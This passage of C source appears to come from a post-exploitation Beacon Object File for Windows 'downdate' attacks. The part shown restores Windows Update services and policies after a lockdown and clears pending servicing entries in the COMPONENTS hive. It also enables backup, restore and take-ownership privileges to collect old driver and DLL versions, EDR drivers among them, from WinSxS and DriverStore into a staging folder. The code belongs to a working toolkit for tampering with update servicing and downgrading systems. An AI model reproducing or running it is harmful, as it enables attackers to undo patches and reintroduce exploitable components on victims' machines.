        int st_ok = ul_set_start_verified(nm, sub, target);

        /* Restore TrustedInstaller start type cleanly or leave to desired target — also keep TrustedInstaller non-disabled */
        ADVAPI32$RegCloseKey(hk);

        /* Restore original key owner from backup SD (best-effort, after ACL clean) */
        if (light || sbuf) {
            char acl_file[600];
            dd_copy(acl_file, LK_DIR "\\acl_", sizeof(acl_file)); dd_append(acl_file, nm, sizeof(acl_file)); dd_append(acl_file, ".bin", sizeof(acl_file));
            if (file_exists(acl_file)) {
                HANDLE af = KERNEL32$CreateFileA(acl_file, GENERIC_READ, 1, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
                if (af != INVALID_HANDLE_VALUE) {
                    BYTE *sd = (BYTE *)KERNEL32$HeapAlloc(KERNEL32$GetProcessHeap(), HEAP_ZERO_MEMORY, 65536);
                    DWORD ar = 0;
                    if (sd && KERNEL32$ReadFile(af, sd, 65000, &ar, NULL) && ar > 16) {
                        void *owner = NULL; int odef = 0;
                        if (ADVAPI32$GetSecurityDescriptorOwner(sd, &owner, &odef) && owner) {
                            char objp[220];
                            dd_copy(objp, "MACHINE\\", sizeof(objp)); dd_append(objp, sub, sizeof(objp));
                            ADVAPI32$SetNamedSecurityInfoA(objp, UL_REG_KEY_TYPE, UL_OWNER_SEC_INFO, owner, NULL, NULL, NULL);
                        }
                    }
                    if (sd) KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, sd);
                    KERNEL32$CloseHandle(af);
                }
            }
        }

        /* Final independent read-back */
        DWORD final_st = 0;
        int verified = reg_read_dword(HKEY_LOCAL_MACHINE, sub, "Start", &final_st) && final_st != 4 && final_st == target;
        if (verified && st_ok) ok_services++;
        uout("[%s] %-14s: Start=%lu (wanted %lu)%s — %s\n", verified ? "+" : "!", nm,
             (unsigned long)final_st, (unsigned long)target,
             verified ? "" : " (NOT VERIFIED)", verified ? "unlocked & verified" : "CHECK FAILED");
    }

    /* Ensure TrustedInstaller not left disabled (needed by CBS/servicing during updates) */
    {
        char tisub[160] = "SYSTEM\\CurrentControlSet\\Services\\TrustedInstaller";
        DWORD tist = 0;
        if (reg_read_dword(HKEY_LOCAL_MACHINE, tisub, "Start", &tist) && tist == 4) {
            reg_write_dword(HKEY_LOCAL_MACHINE, tisub, "Start", 3);
            scm_change_start_quiet("TrustedInstaller", 3);
            uout("[+] TrustedInstaller was Disabled (4) — restored to Manual (3) for CBS servicing\n");
        }
    }

    /* Blocking AU / WindowsUpdate policy cleanup (with backup-aware AUOptions handling) */
    int pol_clean = 1;
    ul_del_reg_val(HKEY_LOCAL_MACHINE, au_sub, "NoAutoUpdate");
    DWORD chk_nv = 0;
    if (reg_read_dword(HKEY_LOCAL_MACHINE, au_sub, "NoAutoUpdate", &chk_nv)) pol_clean = 0;

    int restore_au = 0; DWORD au_val = 4;
    if (sbuf) {
        DWORD ex = 0, v = 0;
        if (parse_uint_line(sbuf, rlen, "pol.AUOptions.exists=", &ex) && ex == 1 &&
            parse_uint_line(sbuf, rlen, "pol.AUOptions.val=", &v) && v >= 2 && v <= 4) {
            restore_au = 1; au_val = v;
        }
    }
    if (restore_au) reg_write_dword(HKEY_LOCAL_MACHINE, au_sub, "AUOptions", au_val);
    else ul_del_reg_val(HKEY_LOCAL_MACHINE, au_sub, "AUOptions");

    const char *wu_pol = "SOFTWARE\\Policies\\Microsoft\\Windows\\WindowsUpdate";
    ul_del_reg_val(HKEY_LOCAL_MACHINE, wu_pol, "SetDisableUXWUAccess");
    ul_del_reg_val(HKEY_LOCAL_MACHINE, wu_pol, "DisableWindowsUpdateAccess");

    uout("[%s] Policy cleanup: NoAutoUpdate %s, AUOptions %s\n",
         pol_clean ? "+" : "!", pol_clean ? "removed & verified" : "STILL PRESENT",
         restore_au ? "restored from pre-lockdown backup" : "cleared (system default)");

    /* Report WSUS status for operator clarity */
    {
        char wuserver[200]; wuserver[0] = 0; DWORD usews = 0;
        reg_read_sz(HKEY_LOCAL_MACHINE, au_sub, "WUServer", wuserver, sizeof(wuserver));
        reg_read_dword(HKEY_LOCAL_MACHINE, au_sub, "UseWUServer", &usews);
        if (usews == 1 && wuserver[0])
            uout("[*] Note: WSUS policy active (UseWUServer=1, %s) — Windows Update will pull approved updates from this WSUS (domain GPO).\n", wuserver);
        else
            uout("[*] Update source: default Windows Update (no local WSUS policy override).\n");
    }

    /* DLL integrity & _BAK restore */
    int dll_ok = 1;
    dll_ok &= ul_restore_dll("wuaueng.dll", 1);
    dll_ok &= ul_restore_dll("wuapi.dll", 1);
    dll_ok &= ul_restore_dll("WaaSMedicSvc.dll", 1);

    /* Re-enable key Windows Update / UpdateOrchestrator / WaaSMedic scheduled tasks */
    int tasks_ok = 0;
    const char *tasks[8] = {
        "\\Microsoft\\Windows\\WindowsUpdate\\Scheduled Start",
        "\\Microsoft\\Windows\\UpdateOrchestrator\\Schedule Scan",
        "\\Microsoft\\Windows\\UpdateOrchestrator\\Schedule Work",
        "\\Microsoft\\Windows\\UpdateOrchestrator\\USO_UxBroker",
        "\\Microsoft\\Windows\\UpdateOrchestrator\\Refresh Settings",
        "\\Microsoft\\Windows\\WaaSMedic\\PerformRemediation",
        "\\Microsoft\\Windows\\WaaSMedic\\Update",
        "\\Microsoft\\Windows\\WindowsUpdate\\Scheduled Start",
    };
    for (int i = 0; i < 7; i++) if (ul_enable_scheduled_task(tasks[i])) tasks_ok++;
    (void)tasks[7];
    uout("[+] Scheduled tasks enabled: %d/7 key WU/Orchestrator/Medic tasks responded OK\n", tasks_ok);

    /* Clear our leftover Deny ACLs/poqexec pending if requested */
    if (clear_pending) {
        ul_del_reg_val(HKEY_LOCAL_MACHINE, "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\SideBySide\\Configuration", "PoqexecCmdline");
        ul_del_reg_val(HKEY_LOCAL_MACHINE, "COMPONENTS\\Configuration", "PoqexecCmdline");
        HKEY seh = NULL;
        if (ADVAPI32$RegOpenKeyExA(HKEY_LOCAL_MACHINE, "SYSTEM\\CurrentControlSet\\Control\\Session Manager", 0, KEY_WRITE, &seh) == 0 && seh) {
            ADVAPI32$RegDeleteValueA(seh, "SetupExecute");
            ADVAPI32$RegCloseKey(seh);
        }
        enable_priv("SeBackupPrivilege"); enable_priv("SeRestorePrivilege");
        LONG lrc = ADVAPI32$RegLoadKeyA(HKEY_LOCAL_MACHINE, "COMPONENTS", "C:\\Windows\\System32\\config\\COMPONENTS");
        if (lrc == 0 || lrc == 183) {
            HKEY ch = NULL;
            if (ADVAPI32$RegOpenKeyExA(HKEY_LOCAL_MACHINE, "COMPONENTS", 0, KEY_SET_VALUE, &ch) == 0 && ch) {
                ADVAPI32$RegDeleteValueA(ch, "PendingXmlIdentifier");
                ADVAPI32$RegCloseKey(ch);
            }
        }
        uout("[+] Cleared PoqexecCmdline and PendingXmlIdentifier (no pending servicing will run at next boot)\n");
    }

    /* Best-effort trigger-start of core update services now */
    {
        const char *start_now[3] = { "CryptSvc", "BITS", "wuauserv" };
        HANDLE scm = ADVAPI32$OpenSCManagerA(NULL, NULL, SC_MANAGER_CONNECT);
        if (scm) {
            for (int i = 0; i < 3; i++) {
                HANDLE svc = ADVAPI32$OpenServiceA(scm, start_now[i], 0x10u /* SERVICE_START */);
                if (svc) {
                    ADVAPI32$StartServiceA(svc, 0, NULL);
                    ADVAPI32$CloseServiceHandle(svc);
                }
            }
            ADVAPI32$CloseServiceHandle(scm);
        }
    }

    if (sbuf) KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, sbuf);

    uout("\n============================================================\n");
    if (ok_services == present_services && present_services > 0 && pol_clean && dll_ok)
        uout("[+] UNLOCK VERIFIED PASS (%d/%d services Start!=4 & read-back verified, policies clean, WU DLLs valid)\n", ok_services, present_services);
    else
        uout("[!] UNLOCK PARTIAL: services OK %d/%d, policies_clean=%d, dlls_ok=%d — review lines marked FAIL above\n",
             ok_services, present_services, pol_clean, dll_ok);
    uout("============================================================\n");
    return (ok_services == present_services && pol_clean) ? 1 : 0;
}


/* ---------------- SHA-256 (FIPS 180-4, pure C, no CRT) ---------------- */
typedef struct {
    uint32_t state[8];
    uint64_t bitlen;
    unsigned char data[64];
    uint32_t datalen;
} SHA256_CTX;

static const uint32_t SHA256_K[64] = {
    0x428a2f98, 0x71374491, 0xb5c0fbcf, 0xe9b5dba5, 0x3956c25b, 0x59f111f1, 0x923f82a4, 0xab1c5ed5,
    0xd807aa98, 0x12835b01, 0x243185be, 0x550c7dc3, 0x72be5d74, 0x80deb1fe, 0x9bdc06a7, 0xc19bf174,
    0xe49b69c1, 0xefbe4786, 0x0fc19dc6, 0x240ca1cc, 0x2de92c6f, 0x4a7484aa, 0x5cb0a9dc, 0x76f988da,
    0x983e5152, 0xa831c66d, 0xb00327c8, 0xbf597fc7, 0xc6e00bf3, 0xd5a79147, 0x06ca6351, 0x14292967,
    0x27b70a85, 0x2e1b2138, 0x4d2c6dfc, 0x53380d13, 0x650a7354, 0x766a0abb, 0x81c2c92e, 0x92722c85,
    0xa2bfe8a1, 0xa81a664b, 0xc24b8b70, 0xc76c51a3, 0xd192e819, 0xd6990624, 0xf40e3585, 0x106aa070,
    0x19a4c116, 0x1e376c08, 0x2748774c, 0x34b0bcb5, 0x391c0cb3, 0x4ed8aa4a, 0x5b9cca4f, 0x682e6ff3,
    0x748f82ee, 0x78a5636f, 0x84c87814, 0x8cc70208, 0x90befffa, 0xa4506ceb, 0xbef9a3f7, 0xc67178f2
};

static uint32_t rotr32(uint32_t x, uint32_t n) { return (x >> n) | (x << (32 - n)); }

static void sha256_transform(SHA256_CTX *ctx, const unsigned char *block) {
    uint32_t m[64];
    uint32_t a, b, c, d, e, f, g, h, t1, t2;
    for (int i = 0; i < 16; i++) {
        m[i] = ((uint32_t)block[i * 4] << 24) | ((uint32_t)block[i * 4 + 1] << 16) |
               ((uint32_t)block[i * 4 + 2] << 8) | (uint32_t)block[i * 4 + 3];
    }
    for (int i = 16; i < 64; i++) {
        uint32_t s0 = rotr32(m[i - 15], 7) ^ rotr32(m[i - 15], 18) ^ (m[i - 15] >> 3);
        uint32_t s1 = rotr32(m[i - 2], 17) ^ rotr32(m[i - 2], 19) ^ (m[i - 2] >> 10);
        m[i] = m[i - 16] + s0 + m[i - 7] + s1;
    }
    a = ctx->state[0]; b = ctx->state[1]; c = ctx->state[2]; d = ctx->state[3];
    e = ctx->state[4]; f = ctx->state[5]; g = ctx->state[6]; h = ctx->state[7];
    for (int i = 0; i < 64; i++) {
        uint32_t S1 = rotr32(e, 6) ^ rotr32(e, 11) ^ rotr32(e, 25);
        uint32_t ch = (e & f) ^ ((~e) & g);
        uint32_t S0 = rotr32(a, 2) ^ rotr32(a, 13) ^ rotr32(a, 22);
        uint32_t maj = (a & b) ^ (a & c) ^ (b & c);
        t1 = h + S1 + ch + SHA256_K[i] + m[i];
        t2 = S0 + maj;
        h = g; g = f; f = e; e = d + t1; d = c; c = b; b = a; a = t1 + t2;
    }
    ctx->state[0] += a; ctx->state[1] += b; ctx->state[2] += c; ctx->state[3] += d;
    ctx->state[4] += e; ctx->state[5] += f; ctx->state[6] += g; ctx->state[7] += h;
}

static void sha256_init(SHA256_CTX *ctx) {
    ctx->datalen = 0; ctx->bitlen = 0;
    ctx->state[0] = 0x6a09e667; ctx->state[1] = 0xbb67ae85; ctx->state[2] = 0x3c6ef372; ctx->state[3] = 0xa54ff53a;
    ctx->state[4] = 0x510e527f; ctx->state[5] = 0x9b05688c; ctx->state[6] = 0x1f83d9ab; ctx->state[7] = 0x5be0cd19;
}

static void sha256_update(SHA256_CTX *ctx, const unsigned char *data, uint32_t len) {
    for (uint32_t i = 0; i < len; i++) {
        ctx->data[ctx->datalen++] = data[i];
        if (ctx->datalen == 64) {
            sha256_transform(ctx, ctx->data);
            ctx->bitlen += 512;
            ctx->datalen = 0;
        }
    }
}

static void sha256_final(SHA256_CTX *ctx, char out_hex[65]) {
    uint32_t i = ctx->datalen;
    ctx->data[i++] = 0x80;
    if (i > 56) {
        while (i < 64) ctx->data[i++] = 0;
        sha256_transform(ctx, ctx->data);
        i = 0;
    }
    while (i < 56) ctx->data[i++] = 0;
    ctx->bitlen += (uint64_t)ctx->datalen * 8;
    for (int j = 7; j >= 0; j--) ctx->data[56 + (7 - j)] = (unsigned char)((ctx->bitlen >> (j * 8)) & 0xff);
    sha256_transform(ctx, ctx->data);
    const char *hex = "0123456789abcdef";
    for (i = 0; i < 32; i++) {
        unsigned char b = (ctx->state[i >> 2] >> ((3 - (i & 3)) * 8)) & 0xff;
        out_hex[i * 2] = hex[b >> 4];
        out_hex[i * 2 + 1] = hex[b & 0xf];
    }
    out_hex[64] = 0;
}

static int str_contains_ci(const char *hay, const char *needle) {
    if (!needle || !needle[0]) return 1;
    size_t nl = dd_strlen(needle);
    for (size_t i = 0; hay[i]; i++) {
        size_t k = 0;
        while (k < nl && hay[i + k]) {
            int a = hay[i + k], b = needle[k];
            if (a >= 'A' && a <= 'Z') a += 32;
            if (b >= 'A' && b <= 'Z') b += 32;
            if (a != b) break;
            k++;
        }
        if (k == nl) return 1;
    }
    return 0;
}

static int ends_with_ci(const char *s, const char *suffix) {
    size_t ls = dd_strlen(s), lf = dd_strlen(suffix);
    if (lf > ls) return 0;
    return dd_icmp(s + ls - lf, suffix) == 0 ? 1 : 0;
}

/* Strong copy using SeBackupPrivilege + 0x02000000u + full sharing, computing SHA-256 on read. */
static int dd_strong_copy(const char *src, const char *dst, DWORD *out_bytes, char out_sha[65], BYTE *buf64k) {
    HANDLE hf = KERNEL32$CreateFileA(src, GENERIC_READ, 7 /* SHARE_READ|WRITE|DELETE */, NULL, OPEN_EXISTING,
                            0x02000000u | 0x08000000 /* SEQUENTIAL_SCAN */, NULL);
    if (hf == INVALID_HANDLE_VALUE) {
        char ntpath[600];
        dd_copy(ntpath, "\\\\?\\", sizeof(ntpath));
        dd_append(ntpath, src, sizeof(ntpath));
        hf = KERNEL32$CreateFileA(ntpath, GENERIC_READ, 7, NULL, OPEN_EXISTING, 0x02000000u, NULL);
    }
    if (hf == INVALID_HANDLE_VALUE) {
        uout("[!] Cannot open source %s (gle=%lu)\n", src, (unsigned long)KERNEL32$GetLastError());
        return 0;
    }
    HANDLE out = KERNEL32$CreateFileA(dst, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (out == INVALID_HANDLE_VALUE) {
        uout("[!] Cannot create staging file %s (gle=%lu)\n", dst, (unsigned long)KERNEL32$GetLastError());
        KERNEL32$CloseHandle(hf);
        return 0;
    }
    SHA256_CTX sctx;
    sha256_init(&sctx);
    DWORD total = 0, r = 0, w = 0;
    int ok = 1;
    while (total < (240u * 1024u * 1024u)) {
        r = 0;
        if (!KERNEL32$ReadFile(hf, buf64k, 65536, &r, NULL)) { ok = 0; break; }
        if (r == 0) break;
        sha256_update(&sctx, buf64k, r);
        if (!KERNEL32$WriteFile(out, buf64k, r, &w, NULL) || w != r) { ok = 0; break; }
        total += w;
    }
    KERNEL32$CloseHandle(out);
    KERNEL32$CloseHandle(hf);
    if (!ok) {
        uout("[!] Read/write failed mid-copy for %s after %lu bytes\n", src, (unsigned long)total);
        return 0;
    }
    sha256_final(&sctx, out_sha);
    if (out_bytes) *out_bytes = total;
    return 1;
}

static void make_col_outname(const char *outdir, const char *src, DWORD ms, DWORD ls, int with_ver, char *outp, size_t cap) {
    dd_copy(outp, outdir, cap);
    dd_append(outp, "\\", cap);
    const char *bn = basename_a(src);
    if (!with_ver) { dd_append(outp, bn, cap); return; }
    if (with_ver == 2) {
        char stem[64], ext[16];
        dd_copy(stem, bn, sizeof(stem)); ext[0] = 0;
        char *dot = NULL;
        for (size_t i = 0; stem[i]; i++) if (stem[i] == '.') dot = stem + i;
        if (dot) { dd_copy(ext, dot, sizeof(ext)); *dot = 0; }
        dd_append(outp, stem, cap); dd_append(outp, "_pf", cap); dd_append(outp, ext, cap);
        return;
    }
    char stem[64], ext[16];
    dd_copy(stem, bn, sizeof(stem));
    ext[0] = 0;
    char *dot = NULL;
    for (size_t i = 0; stem[i]; i++) if (stem[i] == '.') dot = stem + i;
    if (dot) {
        dd_copy(ext, dot, sizeof(ext));
        *dot = 0;
    }
    dd_append(outp, stem, cap);
    dd_append(outp, "_", cap);
    char vs[48];
    ver_str(ms, ls, vs, sizeof(vs));
    dd_append(outp, vs, cap);
    dd_append(outp, ext, cap);
}

/* Search WinSxS once for a specific file name; collect up to MAX_CANDS distinct versions (or newest/oldest). */
static int find_in_winssx(const char *filename, Cand *out, int max_out, int want_all) {
    for (int i = 0; i < max_out; i++) { out[i].ms = 0; out[i].ls = 0; out[i].path[0] = 0; }
    HANDLE hf = INVALID_HANDLE_VALUE;
    WIN32_FIND_DATAA fd;
    dd_memset(&fd, 0, sizeof(fd));
    hf = KERNEL32$FindFirstFileA("C:\\Windows\\WinSxS\\*", &fd);
    int cnt = 0;
    if (hf != INVALID_HANDLE_VALUE) {
        do {
            if (!(fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) || fd.cFileName[0] == '.') continue;
            char full[560];
            dd_copy(full, "C:\\Windows\\WinSxS\\", sizeof(full));
            dd_append(full, fd.cFileName, sizeof(full));
            dd_append(full, "\\", sizeof(full));
            dd_append(full, filename, sizeof(full));
            if (!file_exists(full)) continue;
            DWORD ms = 0, ls = 0;
            if (!read_file_ver(full, &ms, &ls)) { ms = 0; ls = 0; }
            /* deduplicate by (ms, ls) */
            int dup = 0;
            for (int k = 0; k < cnt; k++) if (out[k].ms == ms && out[k].ls == ls) { dup = 1; break; }
            if (dup) continue;
            if (cnt < max_out) {
                out[cnt].ms = ms; out[cnt].ls = ls;
                dd_copy(out[cnt].path, full, sizeof(out[cnt].path));
                cnt++;
            }
        } while (KERNEL32$FindNextFileA(hf, &fd));
        KERNEL32$FindClose(hf);
    }
    /* Also search DriverStore for drivers not in WinSxS (third-party / EDR) when count==0 or want_all */
    if (cnt == 0 || want_all) {
        WIN32_FIND_DATAA dfd;
        dd_memset(&dfd, 0, sizeof(dfd));
        HANDLE dh = KERNEL32$FindFirstFileA("C:\\Windows\\System32\\DriverStore\\FileRepository\\*", &dfd);
        int dcount = 0;
        if (dh != INVALID_HANDLE_VALUE) {
            do {
                if (!(dfd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) || dfd.cFileName[0] == '.') continue;
                char full[560];
                dd_copy(full, "C:\\Windows\\System32\\DriverStore\\FileRepository\\", sizeof(full));
                dd_append(full, dfd.cFileName, sizeof(full));
                dd_append(full, "\\", sizeof(full));
                dd_append(full, filename, sizeof(full));
                if (!file_exists(full)) continue;
                DWORD ms = 0, ls = 0;
                read_file_ver(full, &ms, &ls);
                int dup = 0;
                for (int k = 0; k < cnt; k++) if (out[k].ms == ms && out[k].ls == ls) { dup = 1; break; }
                if (dup) continue;
                if (cnt < max_out) {
                    out[cnt].ms = ms; out[cnt].ls = ls;
                    dd_copy(out[cnt].path, full, sizeof(out[cnt].path));
                    cnt++;
                }
                dcount++;
            } while (KERNEL32$FindNextFileA(dh, &dfd) && dcount < 4000);
            KERNEL32$FindClose(dh);
        }
    }
    return cnt;
}

static void collect_scan_sys_dir(const char *dir_path, const char *pattern, char *srcs, int *ns) {
    if (*ns >= MAX_COLLECT) return;
    char pat[300], full[560];
    dd_copy(pat, dir_path, sizeof(pat));
    dd_append(pat, "\\*.sys", sizeof(pat));
    WIN32_FIND_DATAA fd; dd_memset(&fd, 0, sizeof(fd));
    HANDLE hf = KERNEL32$FindFirstFileA(pat, &fd);
    if (hf == INVALID_HANDLE_VALUE) return;
    do {
        if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) continue;
        if (!str_contains_ci(fd.cFileName, pattern)) continue;
        dd_copy(full, dir_path, sizeof(full));
        dd_append(full, "\\", sizeof(full));
        dd_append(full, fd.cFileName, sizeof(full));
        dd_copy(srcs + (size_t)(*ns) * 560, full, 560);
        (*ns)++;
    } while (KERNEL32$FindNextFileA(hf, &fd) && *ns < MAX_COLLECT);
    KERNEL32$FindClose(hf);
}

static void collect_scan_pf_root(const char *root_dir, const char *pattern, char *srcs, int *ns) {
    char p1[300];
    dd_copy(p1, root_dir, sizeof(p1)); dd_append(p1, "\\*", sizeof(p1));
    WIN32_FIND_DATAA d1; dd_memset(&d1, 0, sizeof(d1));
    HANDLE h1 = KERNEL32$FindFirstFileA(p1, &d1);
    if (h1 == INVALID_HANDLE_VALUE) return;
    do {
        if (!(d1.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY)) continue;
        if (d1.cFileName[0] == '.') continue;
        char dir1[300];
        dd_copy(dir1, root_dir, sizeof(dir1)); dd_append(dir1, "\\", sizeof(dir1)); dd_append(dir1, d1.cFileName, sizeof(dir1));
        collect_scan_sys_dir(dir1, pattern, srcs, ns);
        if (*ns >= MAX_COLLECT) break;
        /* second level */
        char sp2[310];
        dd_copy(sp2, dir1, sizeof(sp2)); dd_append(sp2, "\\*", sizeof(sp2));
        WIN32_FIND_DATAA d2; dd_memset(&d2, 0, sizeof(d2));
        HANDLE h2 = KERNEL32$FindFirstFileA(sp2, &d2);
        if (h2 != INVALID_HANDLE_VALUE) {
            do {
                if (!(d2.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) || d2.cFileName[0] == '.') continue;
                char dir2[300];
                dd_copy(dir2, dir1, sizeof(dir2)); dd_append(dir2, "\\", sizeof(dir2)); dd_append(dir2, d2.cFileName, sizeof(dir2));
                collect_scan_sys_dir(dir2, pattern, srcs, ns);
            } while (KERNEL32$FindNextFileA(h2, &d2) && *ns < MAX_COLLECT);
            KERNEL32$FindClose(h2);
        }
    } while (KERNEL32$FindNextFileA(h1, &d1) && *ns < MAX_COLLECT);
    KERNEL32$FindClose(h1);
}

/* Read-only size lookup for list/plan mode (never creates or modifies anything on disk). */
static DWORD file_size_readonly(const char *path) {
    HANDLE hf = KERNEL32$CreateFileA(path, GENERIC_READ, 7u /* share R/W/D */, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hf == INVALID_HANDLE_VALUE) return 0;
    DWORD sz = KERNEL32$GetFileSize(hf, NULL);
    KERNEL32$CloseHandle(hf);
    return sz == 0xFFFFFFFFu ? 0 : sz;
}

static int do_collect_strong(Pair *in_pairs, int in_count, int flags, const char *out_dir, const char *find_pat) {
    int find_mode = (flags & F_COL_FIND) != 0;
    int all_mode = (flags & F_COL_ALL) != 0;
    int list_mode = (flags & F_COL_LIST) != 0;           /* F_COL_LIST: plan only, emit CANDIDATE lines, zero disk writes */
    int clean_mode = (flags & F_COL_CLEANSTAGE) != 0;     /* F_COL_CLEANSTAGE: remove staged copies after operator verified downloads */

    char clean_out[520];
    dd_copy(clean_out, (out_dir && out_dir[0]) ? out_dir : "C:\\Users\\Public\\downdate-collect", sizeof(clean_out));

    if (clean_mode) {
        /* Safety hard-gate: never allow staging cleanup under C:\Windows (or bare drive root like C:). */
        const char *s = clean_out;
        char pfx[12];
        dd_copy(pfx, "c:\\windows", sizeof(pfx));
        int is_win = 1;
        for (int k = 0; k < 10; k++) {
            char c = s[k];
            if (c >= 'A' && c <= 'Z') c = (char)(c - 'A' + 'a');
            if (c != pfx[k]) { is_win = 0; break; }
        }
        int too_short = (dd_strlen(clean_out) < 4) ? 1 : 0;
        if (is_win || too_short) {
            uout("[-] REFUSED: refusing to clean non-staging/system directory: %s\n", clean_out);
            return 0;
        }
        int delcnt = 0;
        for (int i = 0; i < in_count; i++) {
            const char *bn = basename_a(in_pairs[i].dst);
            if (!bn[0]) continue;
            char dpath[620];
            dd_copy(dpath, clean_out, sizeof(dpath));
            dd_append(dpath, "\\", sizeof(dpath));
            dd_append(dpath, bn, sizeof(dpath));
            if (KERNEL32$DeleteFileA(dpath)) delcnt++;
        }
        char mfile[620];
        dd_copy(mfile, clean_out, sizeof(mfile));
        dd_append(mfile, "\\manifest.tsv", sizeof(mfile));
        KERNEL32$DeleteFileA(mfile);
        BOOL dir_gone = KERNEL32$RemoveDirectoryA(clean_out);
        uout("[+] Cleaned staging %s (%d file(s) removed, dir removed=%s)\n", clean_out, delcnt, dir_gone ? "yes" : "no (non-empty or absent)");
        return 1;
    }

    if (!find_mode && (in_count <= 0 || in_count > MAX_COLLECT)) {
        uout("[-] Collect needs 1..%d file specs (got %d)\n", MAX_COLLECT, in_count);
        return 0;
    }
    if (!BeaconIsAdmin()) {
        uout("[!] Note: collector is running without elevated admin — ACL-protected files may fail to open.\n");
    }
    enable_priv("SeBackupPrivilege");
    enable_priv("SeRestorePrivilege");
    enable_priv("SeTakeOwnershipPrivilege");

    if (!list_mode) {
        ensure_dir("C:\\Users\\Public");
        ensure_dir(clean_out);
    }

    BYTE *buf64k = NULL;
    if (!list_mode) {
        buf64k = (BYTE *)KERNEL32$HeapAlloc(KERNEL32$GetProcessHeap(), HEAP_ZERO_MEMORY, 65536);
        if (!buf64k) { uout("[-] OOM for 64KB copy buffer\n"); return 0; }
    }

    /* Build list of concrete source paths to collect (resolve short names + optional --all and --find). */
    char *srcs = (char *)KERNEL32$HeapAlloc(KERNEL32$GetProcessHeap(), HEAP_ZERO_MEMORY, (size_t)MAX_COLLECT * 560);
    int *want_ver_name = (int *)KERNEL32$HeapAlloc(KERNEL32$GetProcessHeap(), HEAP_ZERO_MEMORY, (size_t)MAX_COLLECT * sizeof(int));
    if (!srcs || !want_ver_name) { KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, buf64k); return 0; }
    int ns = 0;

    if (find_mode && find_pat && find_pat[0]) {
        collect_scan_sys_dir("C:\\Windows\\System32\\drivers", find_pat, srcs, &ns);
        int before_pf = ns;
        collect_scan_pf_root("C:\\Program Files", find_pat, srcs, &ns);
        collect_scan_pf_root("C:\\Program Files (x86)", find_pat, srcs, &ns);
        for (int k = before_pf; k < ns; k++) want_ver_name[k] = 2;
    }

    /* Explicit file specs */
    for (int i = 0; i < in_count && ns < MAX_COLLECT; i++) {
        const char *spec = in_pairs[i].dst;
        if (!spec || !spec[0]) continue;
        int is_path = (spec[0] == '\\' || (spec[0] && spec[1] == ':')) ? 1 : 0;
        if (is_path) {
            if (file_exists(spec)) {
                dd_copy(srcs + ns * 560, spec, 560); want_ver_name[ns] = 0; ns++;
            } else {
                uout("[!] Path not found: %s\n", spec);
            }
            continue;
        }
        /* Name only — resolve from System32\drivers, System32, or WinSxS/DriverStore */
        if (!all_mode) {
            char candp[520];
            dd_copy(candp, "C:\\Windows\\System32\\drivers\\", sizeof(candp)); dd_append(candp, spec, sizeof(candp));
            if (!file_exists(candp)) {
                dd_copy(candp, "C:\\Windows\\System32\\", sizeof(candp)); dd_append(candp, spec, sizeof(candp));
            }
            if (!file_exists(candp)) {
                dd_copy(candp, "C:\\Windows\\SysWOW64\\", sizeof(candp)); dd_append(candp, spec, sizeof(candp));
            }
            if (file_exists(candp)) {
                dd_copy(srcs + ns * 560, candp, 560); want_ver_name[ns] = 0; ns++;
                continue;
            }
            Cand *best = (Cand *)KERNEL32$HeapAlloc(KERNEL32$GetProcessHeap(), HEAP_ZERO_MEMORY, sizeof(Cand) * MAX_CANDS);
            if (best) {
                int n = find_in_winssx(spec, best, MAX_CANDS, 0);
                int best_i = -1;
                for (int k = 0; k < n; k++) {
                    if (best_i < 0 || best[k].ms > best[best_i].ms || (best[k].ms == best[best_i].ms && best[k].ls > best[best_i].ls)) best_i = k;
                }
                if (best_i >= 0) {
                    dd_copy(srcs + ns * 560, best[best_i].path, 560); want_ver_name[ns] = 1; ns++;
                } else uout("[!] File not found anywhere (System32/WinSxS/DriverStore): %s\n", spec);
                KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, best);
            }
        } else {
            /* --all: grab all distinct versions from WinSxS + DriverStore */
            Cand *allc = (Cand *)KERNEL32$HeapAlloc(KERNEL32$GetProcessHeap(), HEAP_ZERO_MEMORY, sizeof(Cand) * MAX_CANDS);
            if (allc) {
                int n = find_in_winssx(spec, allc, MAX_CANDS, 1);
                uout("[*] --all %s: found %d distinct versions in WinSxS/DriverStore\n", spec, n);
                for (int k = 0; k < n && ns < MAX_COLLECT; k++) {
                    dd_copy(srcs + ns * 560, allc[k].path, 560);
                    want_ver_name[ns] = 1;
                    ns++;
                }
                if (n == 0) uout("[!] No versions found for %s\n", spec);
                KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, allc);
            }
        }
    }

    if (list_mode) {
        /* List/plan mode: report resolved source paths, byte sizes and versions — copy NOTHING. */
        for (int i = 0; i < ns; i++) {
            const char *src = srcs + i * 560;
            DWORD ms = 0, ls = 0;
            char vs[40];
            if (read_file_ver(src, &ms, &ls)) ver_str(ms, ls, vs, sizeof(vs)); else dd_copy(vs, "n/a", sizeof(vs));
            DWORD sz = file_size_readonly(src);
            uout("CANDIDATE\t%s\t%lu\t%s\n", src, (unsigned long)sz, vs);
        }
        uout("[*] LIST MODE: %d candidate file(s) resolved (0 bytes written, nothing staged).\n", ns);
        KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, srcs);
        KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, want_ver_name);
        return 1;
    }

    int okc = 0;
    for (int i = 0; i < ns; i++) {
        const char *src = srcs + i * 560;
        DWORD ms = 0, ls = 0;
        char vs[40];
        if (read_file_ver(src, &ms, &ls)) ver_str(ms, ls, vs, sizeof(vs)); else dd_copy(vs, "n/a", sizeof(vs));
        char outp[600];
        make_col_outname(clean_out, src, ms, ls, want_ver_name[i] || all_mode, outp, sizeof(outp));
        DWORD bytes = 0; char sha[65];
        if (dd_strong_copy(src, outp, &bytes, sha, buf64k)) {
